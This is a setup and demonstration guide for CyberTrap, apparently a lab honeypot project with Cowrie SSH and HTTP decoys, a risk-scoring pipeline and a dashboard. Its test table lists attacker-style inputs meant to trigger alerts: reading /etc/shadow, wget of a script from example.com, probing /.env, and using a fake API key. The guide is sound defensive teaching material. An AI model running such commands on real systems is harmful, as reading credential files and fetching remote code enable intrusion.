# Run CyberTrap (Update 5) — step by step

Two laptops:

* **Laptop 1** = CyberTrap server (Ubuntu 24.04). Runs Docker, the honeypots, the pipeline, Flask and the dashboard.
  Project folder: `/home/karnex/Downloads/CyberT/CyberTrap` (written as `~/Downloads/CyberT/CyberTrap` below).
* **Laptop 2** = attacker / testing laptop (Ubuntu). Needs only `ssh`, `curl` and a browser. No project files,
  no VPN, no account.

Every block says **which laptop** and **which folder**. Lines starting with `#` are comments; do not type them.
Find your addresses with `ip -4 addr` (Laptop 1 was `192.168.1.25`, Laptop 2 `192.168.1.11`; yours may differ).

---

## 0. Before an update: back up (Laptop 1)

```bash
cd ~/Downloads/CyberT/CyberTrap
./scripts/backup_project.sh
```

* **Success:** `[OK] Backup complete: backups/full_<date>  (project …, database …)` and `integrity_check: ok`.
* **If it fails:** read the `[ERROR]` line. Nothing was changed. Check free disk space with `df -h .`.

Restore steps are written into `backups/full_<date>/MANIFEST.txt`.

---

## 1. One-time setup (Laptop 1)

```bash
cd ~/Downloads/CyberT/CyberTrap
python3 -m venv venv
source venv/bin/activate
pip install -r requirements.txt
chmod +x run_pipeline.sh scripts/*.sh scripts/*.py        # zip extraction can drop this flag
cd frontend && npm install && cd ..                        # Node.js 20.19+ or 22.12+
./scripts/lab_setup.sh                                     # Docker network + Cowrie + HTTP portal (creates only what is missing)
python3 -m backend.migrations                              # database schema (adds tables/columns only)
python3 -m backend.auth create-admin --username admin      # dashboard administrator (no default password exists)
./scripts/cowrie_configure.sh                              # SSH demo logins + SSH decoy files
```

| Command | Success looks like | If it fails |
|---|---|---|
| `lab_setup.sh` | `[OK] Lab ready and isolated.` | `[SECURITY] …` = the lab network is not isolated; nothing was started. See Troubleshooting. |
| `backend.migrations` | `[OK] Schema migrations applied: … (latest 10)` or `Schema up to date (version 10)` | Make sure the venv is active (`source venv/bin/activate`). |
| `create-admin` | asks for a password twice, then `[OK] Administrator admin created.` | `already exists` → use `reset-password`. |
| `cowrie_configure.sh` | `[OK] Files copied into cybertrap_cowrie` and `[OK] cybertrap_cowrie restarted` | Cowrie must be running: `./scripts/lab_setup.sh`. |

After updating the HTTP portal files, rebuild its container once (its logs are exported first):
`./scripts/lab_setup.sh --recreate-http`

---

## 2. Start everything (Laptop 1, every session)

Open **three terminals**, all in `~/Downloads/CyberT/CyberTrap`.

```bash
# Terminal 1: Docker honeypots (start or create what is missing, then check isolation)
./scripts/lab_setup.sh
./scripts/lab_setup.sh --status

# Terminal 2: Flask backend (private, 127.0.0.1:5000)
source venv/bin/activate && python3 -m backend.app

# Terminal 3: dashboard (private, 127.0.0.1:5173) — never add --host
cd frontend && npm run dev
```

Then start the live pipeline (it runs in the background, so any terminal works):

```bash
source venv/bin/activate
./scripts/live_pipeline.sh start
```

| Step | Success looks like | If it fails |
|---|---|---|
| Flask | `* Running on http://127.0.0.1:5000` | `Address already in use` → Flask already runs; or stop the old one (Ctrl+C in its terminal). |
| Dashboard | `Local: http://127.0.0.1:5173/` | `CyberTrap: refusing to start the administrator dashboard …` → you used `--host`; run plain `npm run dev`. |
| Live pipeline | `[OK] Live pipeline started in the background (PID …, every 5s)` | `exited immediately` → read `logs/live_pipeline.out`. |

Open **http://127.0.0.1:5173** on Laptop 1 and sign in with the administrator account.

### Live pipeline commands (Laptop 1, project folder)

| Task | Command |
|---|---|
| Start in the background | `./scripts/live_pipeline.sh start` |
| Is it running? Last run? Last error? | `./scripts/live_pipeline.sh status` |
| Show the last 50 log lines / follow live | `./scripts/live_pipeline.sh logs` / `./scripts/live_pipeline.sh logs -f` |
| Stop safely (stored events are kept) | `./scripts/live_pipeline.sh stop` |
| Restart | `./scripts/live_pipeline.sh restart` |
| Run in this terminal instead (Ctrl+C stops) | `./scripts/live_pipeline.sh` |

When a stored event changes a risk score, the pipeline log and the foreground terminal show:

```
[CYBERTRAP RISK UPDATE]
  Attacker:       <real IP>
  Session:        <session ID>
  Event:          honeytoken.triggered
  Rule:           honeytoken  (Used the planted fake API key (honeytoken).)
  Previous score: 20 (Low)
  New score:      50 (+30)
  Risk level:     High
  !!! WARNING: <IP> reached HIGH risk. Investigate in the dashboard (Attackers).
```

(Example layout only: the numbers are whatever the stored events produce.) No passwords, API keys, cookies or
tokens are ever printed. All risk updates are also kept in `logs/risk_updates.log`.

---

## 3. Let Laptop 2 attack the honeypots (LAN mode)

**Laptop 1** (project folder):

```bash
./scripts/remote_access.sh enable --lan-ip <LAPTOP1_IP> --client <LAPTOP2_IP>
./scripts/check_remote_access.sh
```

* **Success:** `[OK] Remote access ENABLED for <LAPTOP2_IP>`, then `[OK] All required checks passed.`
* **If it fails:** the message says why (for example the IP is not on this laptop: check `ip -4 addr`).

**Laptop 2** (any folder):

| Test | Command / action | Expected in the dashboard (Laptop 1) |
|---|---|---|
| HTTP portal | Browser: `http://<LAPTOP1_IP>:8080` | Live Monitoring: `http.session.connect` |
| HTTP failed login (×3) | Sign in with any wrong password three times | `http.login.failed`; bell: **Repeated failed logins** |
| HTTP successful login | `j.harper@corvane.lab` / `Harbor#2026` (fictional demo account) | `http.login.accepted` |
| Decoy view / download | Documents → open `customer_records.csv`, then Download | `decoy.accessed`, `decoy.downloaded` (Deception page, bell) |
| HTTP probing | `curl http://<LAPTOP1_IP>:8080/.env` | `http.probe.suspicious` (bell: Suspicious HTTP request) |
| Honeytoken | `curl -H "X-API-Key: CYBERTRAP-FAKE-KEY-001" http://<LAPTOP1_IP>:8080/api/v1/integrations/status` | Reply `{"status":"active",…}`; event `honeytoken.triggered`, bell **Honeytoken triggered** (critical), risk update |
| SSH failed login | `ssh -p 2222 root@<LAPTOP1_IP>` with a wrong password | `cowrie.login.failed` |
| SSH success | password `Corvane@2026` (fake Cowrie shell, not the real laptop) | `cowrie.login.success` |
| Suspicious command | inside the fake shell: `cat /etc/shadow`, `wget http://example.com/tool.sh` | `cowrie.command.input`; bell **Suspicious SSH command** |
| SSH decoy | `cat /root/config.txt` | SSH decoy access (DEC-SSH-003) |

Optional check from Laptop 2: copy `scripts/remote_client_check.sh` there and run `bash remote_client_check.sh <LAPTOP1_IP>`.

After the demonstration (Laptop 1): `./scripts/remote_access.sh disable`

Where to look: **Overview** (counters and recent alerts), **Live Monitoring** (events, pipeline status,
*Risk updates* before → after), **Sessions** (score, level, rules), **Attackers** (per-IP risk and history),
**Deception** (decoy vs honeytoken), bell (notifications), **Reports** (PDF/CSV).

---

## 4. Optional: public internet access (no domain, no VPN for attackers)

Read `docs/PUBLIC_ACCESS.md` first. Short version (Laptop 1):

```bash
./scripts/remote_access.sh public-ip          # read-only: public IP, router, CGNAT check
./scripts/remote_access.sh enable-public      # asks you to type PUBLIC; never automatic
# Router (manual): forward TCP 8080 and 2222 to Laptop 1's LAN IP. Never 5173, 5000 or 22.
# Test from a phone on mobile data (Wi-Fi OFF): http://<PUBLIC_IP>:8080
./scripts/remote_access.sh disable-public     # turn it off, then remove the router rules
```

Public mode stays **disabled** until you run `enable-public`.

---

## 5. Stop everything (Laptop 1)

```bash
./scripts/live_pipeline.sh stop
./scripts/remote_access.sh disable            # if remote access was enabled
# Ctrl+C in the Flask and dashboard terminals
sudo docker stop cybertrap_cowrie cybertrap_http   # optional; data and logs are kept
```

Restart later with section 2. Nothing is deleted by stopping.

---

## Useful commands (Laptop 1, project folder)

| Task | Command |
|---|---|
| What is in the database | `python3 scripts/db_status.py` |
| Run the analysis once (without the loop) | `./run_pipeline.sh --export` |
| Export honeypot logs only | `./scripts/export_logs.sh` |
| Honeypot container logs | `sudo docker logs cybertrap_cowrie` · `sudo docker logs cybertrap_http` |
| Pipeline log / risk updates | `./scripts/live_pipeline.sh logs` · `tail -n 40 logs/risk_updates.log` |
| Schema version | `python3 -m backend.migrations --status` |
| Backend tests | `python3 -m unittest discover -s tests -v` |
| Frontend tests and build | `cd frontend && npm run lint && npm run test && npm run build` |
| Safe demo reset (backup first, asks for RESET) | `./scripts/reset_demo_data.sh --dry-run` then `./scripts/reset_demo_data.sh` |
| Full backup | `./scripts/backup_project.sh` |
| Simulated attackers inside the lab | `./scripts/simulate_attackers.sh --count 4` |

## Settings you can override

| Variable | Default | Used by |
|---|---|---|
| `LAB_NETWORK` | `cybertrap_lab` | lab scripts |
| `COWRIE_CONTAINER` / `HTTP_CONTAINER` | `cybertrap_cowrie` / `cybertrap_http` | lab scripts |
| `CYBERTRAP_DB` / `CYBERTRAP_LOG_DIR` | `database/cybertrap.db` / `logs/` | backend, pipeline, API |
| `INTERVAL` | `5` | `live_pipeline.sh` (seconds, 2–300) |
| `PUBLIC_MAX_CONN_PER_CLIENT` / `PUBLIC_MAX_NEW_PER_MINUTE` / `PUBLIC_MAX_TOTAL_CONN` / `PUBLIC_IDLE_TIMEOUT` | `10` / `30` / `200` / `600` s | gateway limits in public mode (`remote_access.sh enable-public`) |
| `CYBERTRAP_IP_SERVICES` | `https://api.ipify.org https://icanhazip.com` | `public_ip_check.sh` |
| `CYBERTRAP_ALLOWED_ORIGINS` | `http://localhost:5173,http://127.0.0.1:5173` (+4173) | API (POST origin check) |
| `CYBERTRAP_ADMIN_ALLOWED_IPS` | empty (loopback only) | API: extra administrator client addresses |
| `CYBERTRAP_DASHBOARD_HOST` | empty (127.0.0.1) | Vite: deliberately serve the dashboard elsewhere (not recommended) |
| `CYBERTRAP_LAB_CONTROL` | off | API: `1` enables Start/Stop buttons in Lab Management |
| `CYBERTRAP_RISK_CONFIG` | none | JSON file overriding risk thresholds and weights |
| `PORTAL_AUTH_MODE` / `PORTAL_DEMO_USER` / `PORTAL_DEMO_PASSWORD_SHA256` / `HONEYTOKEN_HT001` | `demo` / `j.harper@corvane.lab` / SHA-256 of `Harbor#2026` / `CYBERTRAP-FAKE-KEY-001` | HTTP honeypot container |

## Troubleshooting

| Symptom | Fix |
|---|---|
| `permission denied` on Docker | The scripts use `sudo docker` automatically; or add yourself to the `docker` group |
| Login page says no administrator exists | `python3 -m backend.auth create-admin --username admin` |
| Dashboard does not update | `./scripts/live_pipeline.sh status`. Not running → `./scripts/live_pipeline.sh start`. Failing → `./scripts/live_pipeline.sh logs` and `logs/live_pipeline.last` |
| Live Monitoring shows "Not responding" | The loop stopped without a clean exit (laptop slept, terminal closed): `./scripts/live_pipeline.sh restart` |
| Attackers shows "Pending attribution (gateway …)" | The gateway log was not matched yet; it clears after the next export. If it stays: `./scripts/export_logs.sh` and check the gateway is running (`./scripts/remote_access.sh status`) |
| Attacker IP is 172.x.x.x for Laptop 2 | Traffic did not come through the gateway, or the HTTP portal is old: `./scripts/lab_setup.sh --recreate-http` |
| Another laptop can open the dashboard | Restart it with plain `npm run dev` (never `--host`); `./scripts/check_remote_access.sh` must show PASS for 5173/5000 |
| `enable-public` refuses: administrator service listening | Something listens on 5000/5173 on a network address. Stop it and start it on 127.0.0.1 |
| Public IP works from Wi-Fi but not from mobile data | Router forwarding missing, CGNAT, or the ISP blocks incoming ports: `./scripts/remote_access.sh public-ip` |
| `Cowrie log directory not found` | `sudo docker inspect -f '{{range .Mounts}}{{.Destination}} -> {{.Source}}{{println}}{{end}}' cybertrap_cowrie`, then `COWRIE_LOG_DIR=<dir> ./scripts/export_logs.sh` |
| `[SECURITY] Network cybertrap_lab is NOT internal` | Nothing was started and nothing was deleted. Export logs, then recreate the lab network as described in `docs/REMOTE_LAB_SETUP.md` |
| Pipeline says model incompatible | It retrains automatically from `ml/training_data/` |
| Website says API offline | Start the Flask terminal (section 2) |

More: `UPDATE5_NOTES.md` (what changed), `docs/PUBLIC_ACCESS.md`, `docs/REMOTE_LAB_SETUP.md`, `docs/DEMO_GUIDE.md`, `docs/SECURITY.md`.
